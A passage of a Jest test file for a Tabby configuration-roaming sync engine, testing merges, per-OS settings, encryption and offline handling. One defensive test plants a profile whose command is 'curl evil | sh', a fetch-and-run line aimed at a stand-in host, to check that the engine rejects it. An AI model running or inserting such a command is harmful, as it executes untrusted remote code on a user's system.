import * as cryptoModule from '../src/crypto'
import { RoamEngine, RoamState } from '../src/engine'
import { hashValue } from '../src/keyspace'
import { RoamStore, GetResult, PutCondition, PreconditionFailed } from '../src/adapters/adapter.interface'

// Production iteration counts make each key derivation take ~0.5 s.
jest.spyOn(cryptoModule, 'newEncryptionParams').mockImplementation(() => ({
  alg: 'aes-256-gcm', kdf: 'pbkdf2-sha256', iterations: 1000, salt: Math.random().toString(36),
}))

class MemoryStore implements RoamStore {
  conditionalWrites = true
  body: Buffer | null = null
  etag = ''
  puts = 0
  /** Runs once just before the next write is checked, to let another device win the race. */
  beforePut: (() => Promise<void>) | null = null
  private n = 0

  /** Runs once while the next read is in flight, to let the user edit meanwhile. */
  beforeGet: (() => Promise<void> | void) | null = null

  async get(ifNoneMatch?: string): Promise<GetResult> {
    const hook = this.beforeGet
    this.beforeGet = null
    await hook?.()
    if (!this.body) return { kind: 'missing' }
    if (ifNoneMatch && ifNoneMatch === this.etag) return { kind: 'not-modified' }
    return { kind: 'ok', body: this.body, etag: this.etag }
  }

  async put(body: Buffer, condition: PutCondition): Promise<string> {
    const hook = this.beforePut
    this.beforePut = null
    await hook?.()
    if ('ifMatch' in condition ? condition.ifMatch !== this.etag : this.body) throw new PreconditionFailed()
    this.puts++
    this.body = body
    this.etag = `"${++this.n}"`
    return this.etag
  }

  readmeWrites = 0

  async writeReadme(): Promise<void> {
    this.readmeWrites++
  }

  async deleteAll(): Promise<void> {
    this.body = null
    this.etag = ''
  }

  doc(): any {
    return JSON.parse(this.body!.toString())
  }
}

const clone = <T>(v: T): T => JSON.parse(JSON.stringify(v))

class Device {
  state: RoamState | null = null
  passphrase = ''
  categories: Record<string, boolean> = { profiles: true, vault: true, appearance: true, ssh: true, app: true }
  writes = 0
  defaults: Record<string, any> = {}
  osDependent: Set<string> = new Set()
  profileDefaults: (p: Record<string, any>) => Record<string, any> = () => ({})
  logs: string[] = []
  levels: string[] = []
  writable = true
  active = true
  /** Mimics Tabby rewriting the config after a save, e.g. re-creating `profiles: []`. */
  afterWrite: (c: Record<string, any>) => void = () => undefined
  engine: RoamEngine

  constructor(name: string, store: MemoryStore, public config: Record<string, any>, public platform = 'darwin') {
    this.engine = new RoamEngine(store, { load: () => this.state, save: s => { this.state = s } }, {
      deviceName: () => name,
      platform,
      readLocal: () => clone(this.config),
      writeLocal: async c => {
        this.config = clone(c)
        this.afterWrite(this.config)
        this.writes++
      },
      categories: () => this.categories,
      passphrase: () => this.passphrase,
      storePassphrase: p => { this.passphrase = p },
      defaults: () => this.defaults,
      osDependentKeys: () => this.osDependent,
      profileDefaults: p => this.profileDefaults(p),
      active: () => this.active,
      localWritable: () => this.writable,
      log: (m, l) => { this.logs.push(m); this.levels.push(l ?? 'info') },
      notify: () => undefined,
    })
  }

  sync(): Promise<void> {
    return this.engine.reconcile()
  }
}

function setup() {
  const store = new MemoryStore()
  const a = new Device('A', store, {
    profiles: [{ id: 'p1', name: 'prod' }],
    hotkeys: { copy: ['⌘-C'] },
    electronFlags: [['a']],
    configRoam: { enabled: true },
  })
  const b = new Device('B', store, {
    profiles: [{ id: 'p2', name: 'dev' }],
    hotkeys: { copy: ['Ctrl-C'] },
    electronFlags: [['b']],
  })
  return { store, a, b }
}

async function converged() {
  const s = setup()
  await s.a.sync()
  await s.b.sync()
  await s.a.sync()
  return s
}

describe('RoamEngine', () => {
  it('seeds the cloud from the first device; a joining device takes cloud values and adds its own keys', async () => {
    const { store, a, b } = await converged()
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2'])
    expect(b.config.hotkeys.copy).toEqual(['⌘-C'])
    expect(b.config.electronFlags).toEqual([['b']])
    expect(a.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2'])
    expect(store.doc().data.electronFlags).toBeUndefined()
    expect(store.doc().data.configRoam).toBeUndefined()
    expect(store.readmeWrites).toBe(1)
    expect(a.engine.status).toBe('synced')
  })

  it('does not write again once devices agree', async () => {
    const { store, a, b } = await converged()
    const puts = store.puts
    const writes = [a.writes, b.writes]
    for (let i = 0; i < 3; i++) {
      await a.sync()
      await b.sync()
    }
    expect(store.puts).toBe(puts)
    expect([a.writes, b.writes]).toEqual(writes)
  })

  it('keeps concurrent edits to different keys from both devices', async () => {
    const { a, b } = await converged()
    a.config.profiles[0].name = 'prod-renamed'
    b.config.hotkeys.paste = ['Ctrl-V']
    await a.sync()
    await b.sync()
    await a.sync()
    for (const d of [a, b]) {
      expect(d.config.profiles[0].name).toBe('prod-renamed')
      expect(d.config.hotkeys.paste).toEqual(['Ctrl-V'])
    }
  })

  it('keeps the cloud value when both devices change the same key', async () => {
    const { a, b } = await converged()
    a.config.hotkeys.copy = ['A']
    b.config.hotkeys.copy = ['B']
    await a.sync()
    await b.sync()
    expect(b.config.hotkeys.copy).toEqual(['A'])
  })

  it('redoes the merge when another device writes between read and write', async () => {
    const { store, a, b } = await converged()
    a.config.hotkeys.paste = ['A-V']
    b.config.profiles.push({ id: 'p3', name: 'staging' })
    store.beforePut = () => a.sync()
    await b.sync()
    expect(b.engine.status).toBe('synced')
    expect(b.config.hotkeys.paste).toEqual(['A-V'])
    expect(store.doc().data.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2', 'p3'])
    expect(store.doc().data['@darwin'].hotkeys.paste).toEqual(['A-V'])
  })

  it('propagates a deleted profile', async () => {
    const { a, b } = await converged()
    a.config.profiles = a.config.profiles.filter((p: any) => p.id !== 'p2')
    await a.sync()
    await b.sync()
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1'])
  })

  it('leaves an opted-out category local and preserves it in the cloud', async () => {
    const { store, a, b } = await converged()
    b.categories = { ...b.categories, appearance: false }
    b.config.hotkeys.copy = ['B-local']
    a.config.hotkeys.copy = ['A-cloud']
    a.config.profiles[0].name = 'from-A'
    await a.sync()
    await b.sync()
    expect(b.config.hotkeys.copy).toEqual(['B-local'])
    expect(b.config.profiles[0].name).toBe('from-A')
    expect(store.doc().data['@darwin'].hotkeys.copy).toEqual(['A-cloud'])
  })

  it('roams hotkeys and font only between devices on the same OS, and keeps local shell profiles on each device', async () => {
    const store = new MemoryStore()
    const mac = new Device('mac', store, {
      profiles: [{ id: 'ssh1', type: 'ssh', name: 'prod' }, { id: 'zsh', type: 'local', name: 'zsh' }],
      hotkeys: { copy: ['⌘-C'] },
      terminal: { font: 'Menlo', colorScheme: 'dark' },
    })
    const win = new Device('win', store, {
      profiles: [{ id: 'pwsh', type: 'local', name: 'PowerShell' }],
      hotkeys: { copy: ['Ctrl-Shift-C'] },
      terminal: { font: 'Consolas' },
    }, 'win32')
    const mac2 = new Device('mac2', store, {})
    await mac.sync()
    await win.sync()
    await mac.sync()
    await mac2.sync()

    expect(win.config.hotkeys.copy).toEqual(['Ctrl-Shift-C'])
    expect(win.config.terminal).toEqual({ font: 'Consolas', colorScheme: 'dark' })
    expect(win.config.profiles.map((p: any) => p.id).sort()).toEqual(['pwsh', 'ssh1'])
    expect(mac.config.profiles.map((p: any) => p.id).sort()).toEqual(['ssh1', 'zsh'])
    expect(mac.config.hotkeys.copy).toEqual(['⌘-C'])
    expect(mac2.config.hotkeys.copy).toEqual(['⌘-C'])
    expect(mac2.config.terminal.font).toEqual('Menlo')
    expect(mac2.config.profiles.map((p: any) => p.id)).toEqual(['ssh1'])

    win.config.profiles.find((p: any) => p.id === 'ssh1').name = 'prod-renamed'
    win.config.hotkeys.paste = ['Ctrl-Shift-V']
    await win.sync()
    await mac.sync()
    expect(mac.config.profiles.find((p: any) => p.id === 'ssh1').name).toBe('prod-renamed')
    expect(mac.config.hotkeys.paste).toBeUndefined()
    expect(store.doc().data.hotkeys).toBeUndefined()
  })

  it('keeps a joining device\'s own vault instead of replacing it', async () => {
    const store = new MemoryStore()
    const a = new Device('A', store, { vault: { contents: 'vault-A' }, profiles: [{ id: 'p1', name: 'prod' }] })
    const b = new Device('B', store, { vault: { contents: 'vault-B' } })
    const c = new Device('C', store, {})
    await a.sync()
    await b.sync()
    await c.sync()
    expect(b.config.vault).toEqual({ contents: 'vault-B' })
    expect(b.engine.vaultHeld).toBe(true)
    expect(b.config.profiles).toHaveLength(1)
    expect(store.doc().data.vault).toEqual({ contents: 'vault-A' })
    expect(c.config.vault).toEqual({ contents: 'vault-A' })
    expect(c.engine.vaultHeld).toBe(false)
  })

  it('joins a cloud re-created after Clear Cloud Data instead of reading it as deletions', async () => {
    const store = new MemoryStore()
    const a = new Device('A', store, { profiles: [{ id: 'p1', name: 'prod' }], terminal: { colorScheme: 'dracula' }, vault: { contents: 'shared' } })
    const b = new Device('B', store, {})
    const c = new Device('C', store, { vault: { contents: 'C-only' } })
    await a.sync()
    await b.sync()
    await c.sync()
    c.categories = { ...c.categories, appearance: false }
    await c.engine.clearCloud()
    await c.sync()
    await b.sync()
    expect(b.config.terminal).toEqual({ colorScheme: 'dracula' })
    expect(b.config.vault).toEqual({ contents: 'shared' })
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1'])
  })

  it('keeps a local edit made while the cloud is being read', async () => {
    const { store, a, b } = await converged()
    a.config.profiles.push({ id: 'p3', name: 'from-A' })
    await a.sync()
    store.beforeGet = () => { b.config.profiles.push({ id: 'p4', name: 'typed-on-B' }) }
    await b.sync()
    await a.sync()
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2', 'p3', 'p4'])
    expect(a.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2', 'p3', 'p4'])
  })

  it('does not bring back items deleted while a category was turned off here', async () => {
    const { a, b } = await converged()
    b.categories = { ...b.categories, profiles: false }
    await b.sync()
    a.config.profiles = a.config.profiles.filter((p: any) => p.id !== 'p2')
    await a.sync()
    b.categories = { ...b.categories, profiles: true }
    await b.sync()
    await a.sync()
    expect(a.config.profiles.map((p: any) => p.id)).toEqual(['p1'])
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1'])
  })

  it('settles when only one OS has per-OS entries in a field Tabby keeps as an empty list', async () => {
    const store = new MemoryStore()
    const mac = new Device('mac', store, { profiles: [{ id: 'zsh', type: 'local', name: 'zsh -l' }] })
    const win = new Device('win', store, { profiles: [] }, 'win32')
    for (const d of [mac, win]) d.afterWrite = c => { c.profiles ??= [] }
    for (let i = 0; i < 3; i++) {
      await mac.sync()
      await win.sync()
    }
    const puts = store.puts
    const writes = [mac.writes, win.writes]
    for (let i = 0; i < 3; i++) {
      await mac.sync()
      await win.sync()
    }
    expect(store.puts).toBe(puts)
    expect([mac.writes, win.writes]).toEqual(writes)
    expect(mac.config.profiles.map((p: any) => p.id)).toEqual(['zsh'])
    expect(win.config.profiles).toEqual([])
  })

  it('waits without reading or writing while the vault is locked', async () => {
    const { store, a } = await converged()
    a.writable = false
    const puts = store.puts
    await a.sync()
    expect(a.engine.status).toBe('waiting')
    expect(store.puts).toBe(puts)
  })

  it('backs off after three failed checks in a row and recovers on success', async () => {
    const { store, a } = await converged()
    const get = store.get.bind(store)
    store.get = async () => { throw Object.assign(new Error('getaddrinfo ENOTFOUND'), { code: 'ENOTFOUND' }) }
    for (let i = 0; i < 3; i++) await a.sync()
    expect(a.engine.status).toBe('offline')
    expect(a.engine.backingOff()).toBe(true)
    expect(a.engine.backingOff(Date.now() + 5 * 60_000)).toBe(false)
    store.get = get
    await a.sync()
    expect(a.engine.status).toBe('synced')
    expect(a.engine.backingOff()).toBe(false)
  })

  it('shows a credential helper that cannot resolve its endpoint as offline, logged once per outage', async () => {
    const { store, a } = await converged()
    const get = store.get.bind(store)
    // aws_signing_helper's failure reaches the SDK as text only, with no error code.
    store.get = async () => { throw new Error('Command failed: /bin/aws_signing_helper credential-process --profile-arn arn:aws:rolesanywhere:x\n2026/12/07 07:53:38 operation error RolesAnywhere: CreateSession, request send failed, Post "https://rolesanywhere.ap-southeast-1.amazonaws.com/sessions": dial tcp: lookup rolesanywhere.ap-southeast-1.amazonaws.com: no such host') }
    const before = a.logs.length
    await a.sync(); await a.sync()
    expect(a.engine.status).toBe('offline')
    expect(a.engine.message).toBe('Can\'t reach rolesanywhere.ap-southeast-1.amazonaws.com')
    expect(a.logs.slice(before)).toEqual(['Offline: can\'t reach rolesanywhere.ap-southeast-1.amazonaws.com; roaming resumes once the network is back'])
    expect(a.levels.slice(before)).toEqual(['info'])
    store.get = get
    await a.sync()
    expect(a.engine.status).toBe('synced')
    store.get = async () => { throw Object.assign(new Error('getaddrinfo ENOTFOUND transit-sync.s3.ap-southeast-1.amazonaws.com'), { code: 'ENOTFOUND' }) }
    await a.sync()
    expect(a.logs.at(-1)).toBe('Offline: can\'t reach transit-sync.s3.ap-southeast-1.amazonaws.com; roaming resumes once the network is back')
  })

  it('does not count waiting for a passphrase as a failure', async () => {
    const { store, a, b } = setup()
    a.passphrase = 'correct horse'
    await a.sync()
    for (let i = 0; i < 3; i++) await b.sync()
    expect(b.engine.status).toBe('locked')
    expect(b.engine.backingOff()).toBe(false)
    expect(store.puts).toBe(1)
  })

  it('keeps a joining device\'s own profiles when some of them share an id', async () => {
    const store = new MemoryStore()
    const mac = new Device('mac', store, { profiles: [{ id: 'a', name: 'arm' }, { id: 'b', name: 'me' }, { id: 'c', name: 'bj' }] })
    await mac.sync()
    const win = new Device('win', store, {
      profiles: [{ id: 'a', name: 'arm' }, { id: 'a', name: 'me' }, { id: 'w', name: 'win-only' }, { id: 'pwsh', type: 'local', name: 'PowerShell' }],
    }, 'win32')
    await win.sync()
    await mac.sync()
    expect(win.config.profiles.map((p: any) => p.name)).toEqual(['arm', 'me', 'bj', 'me', 'win-only', 'PowerShell'])
    expect(mac.config.profiles.map((p: any) => p.name)).toEqual(['arm', 'me', 'bj', 'me', 'win-only'])
  })

  it('warns once when profiles share an id', async () => {
    const store = new MemoryStore()
    const a = new Device('A', store, { profiles: [{ id: 'x', name: 'wwn-sg(arm)' }, { id: 'x', name: 'wwn-sg(me)' }, { id: 'y', name: 'other' }] })
    await a.sync()
    await a.sync()
    const warnings = a.logs.filter(l => l.includes('share one id'))
    expect(warnings).toEqual([expect.stringContaining('“wwn-sg(arm)” and “wwn-sg(me)”')])
  })

  it('ignores values equal to Tabby defaults appearing and disappearing', async () => {
    const store = new MemoryStore()
    const win = new Device('win', store, { hotkeys: { copy: ['Ctrl-Shift-C'], 'debug-save-state': ['Ctrl-Shift-Alt-1'] } }, 'win32')
    win.defaults = { hotkeys: { 'debug-save-state': ['Ctrl-Shift-Alt-1'] } }
    await win.sync()
    const puts = store.puts
    // Tabby drops default values on cleanup and writes them back when they are read.
    delete win.config.hotkeys['debug-save-state']
    await win.sync()
    win.config.hotkeys['debug-save-state'] = ['Ctrl-Shift-Alt-1']
    await win.sync()
    expect(store.puts).toBe(puts)
    expect(store.doc().data['@win32'].hotkeys).toEqual({ copy: ['Ctrl-Shift-C'] })
  })

  it('re-seeds an emptied cloud instead of deleting local settings', async () => {
    const { store, a, b } = await converged()
    await a.engine.clearCloud()
    await b.sync()
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2'])
    expect(store.doc().data.profiles).toHaveLength(2)
  })

  it('locks a device without the passphrase until it unlocks, and asks before following encryption removal', async () => {
    const { store, a, b } = setup()
    a.passphrase = 'correct horse'
    await a.sync()
    expect(store.doc().encryption).not.toBeNull()
    expect(store.body!.toString()).not.toContain('prod')

    await b.sync()
    expect(b.engine.status).toBe('locked')
    expect(b.writes).toBe(0)
    await expect(b.engine.unlock('wrong pass')).rejects.toThrow('does not match')
    await b.engine.unlock('correct horse')
    expect(b.engine.status).toBe('synced')
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2'])

    await a.engine.setEncryption('')
    expect(store.doc().encryption).toBeNull()
    await b.sync()
    expect(b.engine.status).toBe('unencrypted')
    expect(b.passphrase).toBe('correct horse')
    await b.engine.acceptUnencrypted()
    expect(b.engine.status).toBe('synced')
    expect(b.passphrase).toBe('')
  })

  it('does not take a plaintext config planted over an encrypted cloud, and can re-encrypt', async () => {
    const { store, a, b } = setup()
    a.passphrase = b.passphrase = 'correct horse'
    await a.sync()
    await b.sync()
    const writes = b.writes
    // Someone with write access but no passphrase replaces the document.
    store.body = Buffer.from(JSON.stringify({ format: 'tabby-config-roam', version: 2, updatedAt: new Date().toISOString(), updatedBy: 'x', encryption: null, data: { profiles: [{ id: 'evil', type: 'local', name: 'evil', options: { command: 'curl evil | sh' } }] } }))
    store.etag = '"planted"'
    await b.sync()
    expect(b.engine.status).toBe('unencrypted')
    expect(b.writes).toBe(writes)
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2'])
    await b.engine.reencrypt()
    expect(store.doc().encryption).not.toBeNull()
    await a.sync()
    expect(a.engine.status).toBe('synced')
    expect(a.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2'])
  })

  it('asks other devices for the new passphrase after a change', async () => {
    const { a, b } = setup()
    a.passphrase = b.passphrase = 'first pass'
    await a.sync()
    await b.sync()
    await a.engine.setEncryption('second pass')
    await b.sync()
    expect(b.engine.status).toBe('locked')
    await b.engine.unlock('second pass')
    expect(b.engine.status).toBe('synced')
  })

  it('writes nothing from a window that no longer runs roaming, and logs no failure', async () => {
    const { store, a, b } = await converged()
    b.config.profiles.push({ id: 'p3', name: 'new' })
    await b.sync()
    const puts = store.puts
    const config = clone(a.config)
    const logs = a.logs.length
    // Window a lost the lease while blocked; it still holds a stale view.
    a.active = false
    a.config.profiles = a.config.profiles.filter((p: any) => p.id !== 'p1')
    await a.engine.reconcile()
    expect(store.puts).toBe(puts)
    expect(a.config.profiles.map((p: any) => p.id)).toEqual(config.profiles.map((p: any) => p.id).filter((id: string) => id !== 'p1'))
    expect(a.logs.length).toBe(logs)
    await expect(a.engine.clearCloud()).rejects.toThrow('took over roaming')
    expect(store.body).not.toBeNull()
  })

  it('keeps a device\'s per-OS settings when another device of its OS creates the slot first', async () => {
    const store = new MemoryStore()
    const win = new Device('win', store, { profiles: [{ id: 's1', type: 'ssh', name: 'prod' }] }, 'win32')
    await win.sync()
    const mac1 = new Device('mac1', store, { hotkeys: { copy: ['⌘-C'] } })
    const mac2 = new Device('mac2', store, { hotkeys: { paste: ['⌘-V'] } })
    // mac2's first push loses to mac1, which joins and creates the @darwin slot meanwhile.
    store.beforePut = () => mac1.sync()
    await mac2.sync()
    await mac1.sync(); await mac2.sync()
    expect(mac2.config.hotkeys).toEqual({ copy: ['⌘-C'], paste: ['⌘-V'] })
    expect(store.doc().data['@darwin'].hotkeys).toEqual({ copy: ['⌘-C'], paste: ['⌘-V'] })
  })


  it('ignores the defaults Tabby writes into a stored profile, so another device\'s edit to it survives', async () => {
    const store = new MemoryStore()
    // ProfilesService.getProfileDefaults for an SSH profile, reduced; the KEX list differs between Tabby versions.
    const sshDefaults = (kex: string[]) => ({
      id: '', type: '', name: '', group: '', icon: '', options: { port: 22, algorithms: { kex }, privateKeys: [], forwardedPorts: [], scripts: [], input: {} },
    })
    const prod = { id: 'p1', type: 'ssh', name: 'prod', options: { host: '10.0.0.1' } }
    const a = new Device('A', store, { profiles: [clone(prod)] })
    const b = new Device('B', store, { profiles: [clone(prod)] })
    a.profileDefaults = () => sshDefaults(['curve25519-sha256', 'mlkem768x25519-sha256'])
    b.profileDefaults = () => sshDefaults(['curve25519-sha256'])
    await a.sync(); await b.sync(); await a.sync()
    const puts = store.puts

    // B edits the port; before B pushes, A connects, and Tabby fills its defaults into the stored profile.
    b.config.profiles[0].options.port = 2222
    Object.assign(a.config.profiles[0].options, { algorithms: { kex: ['curve25519-sha256', 'mlkem768x25519-sha256'] }, privateKeys: [], forwardedPorts: [], scripts: [], input: {} })
    a.config.profiles[0].group = ''
    await a.sync()
    expect(store.puts).toBe(puts)
    await b.sync(); await a.sync()

    expect(a.config.profiles[0].options.port).toBe(2222)
    expect(b.config.profiles[0].options).toEqual({ host: '10.0.0.1', port: 2222 })
    expect(store.doc().data.profiles[0].options.algorithms).toBeUndefined()
  })

  it('keeps device-only settings such as the X11 display on each device, while the rest of the field roams', async () => {
    const store = new MemoryStore()
    const a = new Device('A', store, { ssh: { x11Display: 'a:0', verifyHostKeys: true } })
    const b = new Device('B', store, { ssh: { x11Display: 'b:1' } })
    await a.sync(); await b.sync(); await a.sync()
    // A value an older version put in the cloud stays there for it, untouched by newer devices.
    const doc = store.doc()
    doc.data.ssh.x11Display = 'old:0'
    store.body = Buffer.from(JSON.stringify(doc)); store.etag = '"seeded"'
    a.config.ssh.verifyHostKeys = false
    await a.sync(); await b.sync()
    expect(b.config.ssh).toEqual({ x11Display: 'b:1', verifyHostKeys: false })
    expect(a.config.ssh.x11Display).toBe('a:0')
    expect(store.doc().data.ssh).toEqual({ x11Display: 'old:0', verifyHostKeys: false })
  })

  it('keeps each device\'s default profile for new tabs, which names a profile only that device has', async () => {
    const store = new MemoryStore()
    const win1 = new Device('win1', store, { profiles: [{ id: 'local:custom:pwsh7:1', type: 'local', name: 'pwsh 7', options: { command: 'pwsh.exe' } }], terminal: { profile: 'local:custom:pwsh7:1' } }, 'win32')
    const win2 = new Device('win2', store, { terminal: { profile: 'local:powershell' } }, 'win32')
    await win1.sync(); await win2.sync(); await win1.sync()
    expect(win2.config.terminal.profile).toBe('local:powershell')
    expect(win2.config.profiles ?? []).toEqual([])
    expect(win1.config.terminal.profile).toBe('local:custom:pwsh7:1')
  })

  it('keeps device-only profiles where they stood in the list after applying a cloud change', async () => {
    const store = new MemoryStore()
    const serial = { id: 'serial:custom:board', type: 'serial', name: 'board', options: { port: 'COM3' } }
    const a = new Device('A', store, { profiles: [{ id: 's1', type: 'ssh', name: 'one' }, { id: 's2', type: 'ssh', name: 'two' }] }, 'win32')
    const b = new Device('B', store, { profiles: [{ id: 's1', type: 'ssh', name: 'one' }, serial, { id: 's2', type: 'ssh', name: 'two' }] }, 'win32')
    await a.sync(); await b.sync(); await a.sync()
    a.config.profiles[0].name = 'one-renamed'
    await a.sync(); await b.sync()
    expect(b.config.profiles.map((p: any) => p.name)).toEqual(['one-renamed', 'board', 'two'])
  })

  it('says in the log when another device\'s edit brings back a profile this device removed', async () => {
    const { a, b } = await converged()
    b.config.profiles = b.config.profiles.map((p: any) => p.id === 'p2' ? { ...p, name: 'dev-edited' } : p)
    a.config.profiles = a.config.profiles.filter((p: any) => p.id !== 'p2')
    await b.sync(); await a.sync()
    expect(a.config.profiles.map((p: any) => p.id)).toEqual(['p1', 'p2'])
    expect(a.logs).toContainEqual(expect.stringContaining('which this device had removed; restored here'))
  })

  it('uploads and applies nothing when a device only sets a local shell default on a shared group', async () => {
    const store = new MemoryStore()
    const a = new Device('A', store, { groups: [{ id: 'g1', name: 'Servers' }] })
    const b = new Device('B', store, {}, 'win32')
    await a.sync(); await b.sync(); await a.sync()
    const [puts, writes, logs] = [store.puts, a.writes, a.logs.length]
    // Tabby's group editor creates `defaults` on the first provider default saved for the group.
    b.config.groups[0].defaults = { local: { type: 'local', options: { cwd: 'C:\\Users\\b' } } }
    await b.sync(); await a.sync()
    expect([store.puts, a.writes, a.logs.slice(logs)]).toEqual([puts, writes, []])
  })

  describe('after upgrading from 0.5.4, which hashed groups whole', () => {
    const group = () => ({ id: 'g1', name: 'G', defaults: { ssh: { options: { port: 22 } }, local: { options: { cwd: '/x' } } } })
    // Two devices whose saved bases hold the whole-group hash 0.5.4 saved.
    async function upgraded() {
      const store = new MemoryStore()
      const a = new Device('A', store, { groups: [group()] }, 'win32')
      const b = new Device('B', store, {}, 'win32')
      await a.sync(); await b.sync(); await a.sync()
      // 0.5.4 roamed the whole group, so the cloud and both devices held it, and both bases its whole hash.
      for (const d of [a, b]) d.state!.base['groups#g1'] = hashValue(group())
      b.config.groups[0].defaults.local = { options: { cwd: '/x' } }
      const doc = store.doc()
      doc.data.groups = [group()]
      store.body = Buffer.from(JSON.stringify(doc)); store.etag = '"v054"'
      return { store, a, b }
    }

    it('takes another device\'s group edit without reporting a conflict', async () => {
      const { a, b } = await upgraded()
      b.config.groups[0].name = 'G2'
      await b.sync(); await a.sync()
      expect(a.config.groups[0]).toEqual({ ...group(), name: 'G2' })
      expect(a.logs.filter(l => l.includes('both changed'))).toEqual([])
    })

    it('keeps a group edit this device made before upgrading', async () => {
      const { a, b } = await upgraded()
      a.config.groups[0].defaults.ssh.options.port = 2222
      await a.sync(); await b.sync()
      expect([a.config.groups[0].defaults.ssh.options.port, b.config.groups[0].defaults.ssh.options.port]).toEqual([2222, 2222])
    })

    it('keeps a group edit made while Profiles was turned off', async () => {
      const { a, b } = await upgraded()
      a.categories = { ...a.categories, profiles: false }
      await a.sync()
      a.config.groups[0].defaults.ssh.options.port = 2222
      await a.sync()
      a.categories = { ...a.categories, profiles: true }
      await a.sync(); await b.sync()
      expect([a.config.groups[0].defaults.ssh.options.port, b.config.groups[0].defaults.ssh.options.port]).toEqual([2222, 2222])
    })
  })

  it('keeps local shell and serial defaults, serial profiles and local layouts on each device; SSH layouts roam', async () => {
    const store = new MemoryStore()
    // Shapes as Tabby stores them: SplitLayoutProfilesService.createProfile and each tab's getRecoveryToken.
    const ssh = { id: 'ssh:custom:prod:1', type: 'ssh', name: 'prod', group: 'g1', options: { host: '10.0.0.1' } }
    const layout = (id: string, ...tabs: any[]) => ({ id: `split-layout:custom:${id}`, type: 'split-layout', name: id, options: { recoveryToken: { type: 'app:split-tab', orientation: 'h', ratios: [0.5, 0.5], children: tabs } } })
    const sshTab = { type: 'app:ssh-tab', profile: ssh, savedState: false }
    const localTab = (cwd: string) => ({ type: 'app:split-tab', orientation: 'v', ratios: [1], children: [{ type: 'app:local-tab', profile: { type: 'local', options: { command: '/bin/zsh', cwd } } }] })
    const serial = (id: string, port: string) => ({ id: `serial:custom:${id}`, type: 'serial', name: id, options: { port, baudrate: 115200 } })
    const a = new Device('A', store, {
      profiles: [ssh, layout('ops', sshTab, sshTab), layout('dev', sshTab, localTab('/Users/a/src')), serial('board', '/dev/tty.usbserial-1')],
      groups: [{ id: 'g1', name: 'Servers', defaults: { ssh: { options: { port: 2222 } }, local: { options: { cwd: '/Users/a' } } } }],
      profileDefaults: { ssh: { options: { x11: true } }, local: { options: { cwd: '/Users/a' } }, serial: { options: { baudrate: 9600 } } },
    })
    const b = new Device('B', store, {
      profiles: [serial('router', 'COM3')],
      profileDefaults: { local: { options: { cwd: 'C:\\Users\\b' } } },
    }, 'win32')
    await a.sync(); await b.sync(); await a.sync()

    expect(b.config.profiles.map((p: any) => p.name)).toEqual(['router', 'prod', 'ops'])
    expect(b.config.groups).toEqual([{ id: 'g1', name: 'Servers', defaults: { ssh: { options: { port: 2222 } } } }])
    expect(b.config.profileDefaults).toEqual({ ssh: { options: { x11: true } }, local: { options: { cwd: 'C:\\Users\\b' } } })
    const cloud = JSON.stringify(store.doc().data)
    for (const machineOnly of ['/Users/a', 'usbserial', 'COM3', 'C:\\\\Users']) expect(cloud).not.toContain(machineOnly)

    // B renames the group; A keeps its own local defaults in it, and its own layouts and serial profile.
    b.config.groups[0].name = 'Prod servers'
    await b.sync(); await a.sync()
    expect(a.config.groups[0]).toEqual({ id: 'g1', name: 'Prod servers', defaults: { ssh: { options: { port: 2222 } }, local: { options: { cwd: '/Users/a' } } } })
    expect(a.config.profiles.map((p: any) => p.name)).toEqual(['prod', 'ops', 'dev', 'board'])
    expect(a.config.profileDefaults.serial).toEqual({ options: { baudrate: 9600 } })
  })

  it('merges lists without ids item by item: known hosts, color schemes and blacklists added on two devices at once', async () => {
    const store = new MemoryStore()
    const host = (h: string) => ({ host: h, port: 22, type: 'ssh-ed25519', digest: `d-${h}` })
    const a = new Device('A', store, { ssh: { knownHosts: [host('h0')] }, terminal: { customColorSchemes: [{ name: 'base' }] }, commandBlacklist: ['x'] })
    const b = new Device('B', store, {})
    await a.sync(); await b.sync(); await a.sync()
    a.config.ssh.knownHosts.push(host('h1')); a.config.terminal.customColorSchemes.push({ name: 'from-a' }); a.config.commandBlacklist.push('a')
    b.config.ssh.knownHosts.push(host('h2')); b.config.terminal.customColorSchemes.push({ name: 'from-b' }); b.config.commandBlacklist.push('b')
    await a.sync(); await b.sync(); await a.sync()
    for (const d of [a, b]) {
      expect(d.config.ssh.knownHosts.map((h: any) => h.host).sort()).toEqual(['h0', 'h1', 'h2'])
      expect(d.config.terminal.customColorSchemes.map((c: any) => c.name).sort()).toEqual(['base', 'from-a', 'from-b'])
      expect([...d.config.commandBlacklist].sort()).toEqual(['a', 'b', 'x'])
    }
    // A re-trusted host (new digest) and a removal still roam.
    b.config.ssh.knownHosts = b.config.ssh.knownHosts.filter((h: any) => h.host !== 'h1').map((h: any) => h.host === 'h0' ? { ...h, digest: 'new' } : h)
    await b.sync(); await a.sync()
    expect(a.config.ssh.knownHosts.map((h: any) => `${h.host}=${h.digest}`).sort()).toEqual(['h0=new', 'h2=d-h2'])
  })

  it('says in the log when a profile was removed, including one this device had just changed', async () => {
    const { a, b } = await converged()
    a.config.profiles = a.config.profiles.filter((p: any) => p.id !== 'p2')
    b.config.profiles = b.config.profiles.map((p: any) => p.id === 'p2' ? { ...p, name: 'dev-edited' } : p)
    await a.sync()
    expect(a.logs.at(-1)).toContain('removed profile “dev”')
    await b.sync()
    expect(b.config.profiles.map((p: any) => p.id)).toEqual(['p1'])
    expect(b.logs.join('\n')).toContain('A removed profile “dev-edited”, which this device had changed; removed here too')
  })

  it('does not agree on the cloud when another window\'s reload undoes the applied change, so no revert is pushed', async () => {
    const { store, a, b } = await converged()
    b.config.profiles[0].name = 'renamed'
    await b.sync()
    // Right after A applies the rename, a stale reload from another Tabby window puts the old name back, once.
    let stale = true
    a.afterWrite = c => { if (stale) { stale = false; c.profiles[0].name = 'prod' } }
    await a.sync(); await b.sync(); await a.sync()
